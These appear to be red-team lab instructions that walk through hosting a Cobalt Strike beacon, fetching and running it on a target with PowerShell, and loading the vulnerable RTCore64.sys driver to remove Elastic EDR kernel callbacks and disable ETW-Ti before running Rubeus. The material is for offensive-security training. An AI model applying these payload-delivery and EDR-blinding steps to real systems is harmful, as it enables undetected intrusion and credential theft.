!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to disable kernel callbacks & ETW-Ti and see how it impacts Elastic's ability to detect postex commands.  This lab has been deployed without the process-inject changes to Malleable C2.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

# Generate and host payload

1. [ ] Launch Cobalt Strike and connect to the Team Server.
2. [ ] Generate a payload.
    1. **Payloads > Windows Stageless Payload**
    2. Listener: http
    3. Click **Generate**
    4. Save to *C:\Payloads\beacon_x64.exe*
3. [ ] Host the payload.
    1. **Site Management > Host File**
    2. File: +++C:\Payloads\beacon_x64.exe+++
    3. Local URI: +++/beacon_x64.exe+++
    4. Click **Launch**
4. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and login with +++@lab.VirtualMachine(lon-wkstn-1).Password+++.
5. [ ] Download and execute the payload (as a local admin).
 
	```powershell
    iwr -Uri "http://www.bleepincomputer.com/beacon_x64.exe" -OutFile "C:\Users\pchilds\Downloads\beacon_x64.exe"
    Start-Process -FilePath "C:\Users\pchilds\Downloads\beacon_x64.exe" -Verb RunAs
    ```

6. [ ] Switch back to the @lab.VirtualMachine(attacker-desktop).SelectLink.
7. [ ] Unload *crystalkit.cna* so we lose all of our postex evasion.
8. [ ] Interact with Beacon and run a noisy postex command:

	```beacon-nocolor
	execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe klist
	```

9. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink.
10. [ ] Go to +++https://10.10.120.200:5601+++ and login with +++elastic+++.
11. [ ] Select the alerts and mark them as closed.
12. [ ] Switch back to the @lab.VirtualMachine(attacker-desktop).SelectLink again.

===

# Vulnerable driver

1. [ ] Spawn another Beacon in a Microsoft signed executable.
    1. +++spawnto x64 %windir%\sysnative\Defrag.exe+++
    2. +++spawn tcp-local+++

3. [ ] Interact with this new Beacon.
3. [ ] Upload the driver.
    1. +++cd C:\Windows\System32\drivers+++
    2. +++upload C:\Tools\driver-bofs\RTCore64.sys+++

3. [ ] Run the driver.
    1. +++run sc create RTCore type= kernel binPath= C:\Windows\System32\drivers\RTCore64.sys+++
    2. +++run sc start RTCore+++

4. [ ] Load the *kernel.cna* Aggressor Script located in *C:\Tools\driver-bofs*.

4. [ ] List current kernel callbacks:
    1. +++callback_list+++

5. [ ] Disable all callbacks for *elastic-endpoint-driver.sys*.
    1. +++callback_remove 0 elastic-endpoint-driver.sys+++
    2. +++callback_remove 1 elastic-endpoint-driver.sys+++
    3. +++callback_remove 2 elastic-endpoint-driver.sys+++
    4. +++callback_remove 3 elastic-endpoint-driver.sys+++
    5. +++callback_remove 5 elastic-endpoint-driver.sys+++

6. [ ] Disable ETW-TI.
    1. +++etw_disable {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}+++

8. [ ] Unload and delete the driver.
    1. +++run sc stop RTCore+++
    2. +++run sc delete RTCore+++
    3. +++rm RTCore64.sys+++

9. [ ] Run the same postex command again:
    1. +++execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe klist+++

10. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and see if any alerts were generated.

	> [!hint] Hopefully not 🤞🏻

<br />

> [!knowledge] In this lab, you have used a vulnerable driver to disable EDR telemetry in the kernel.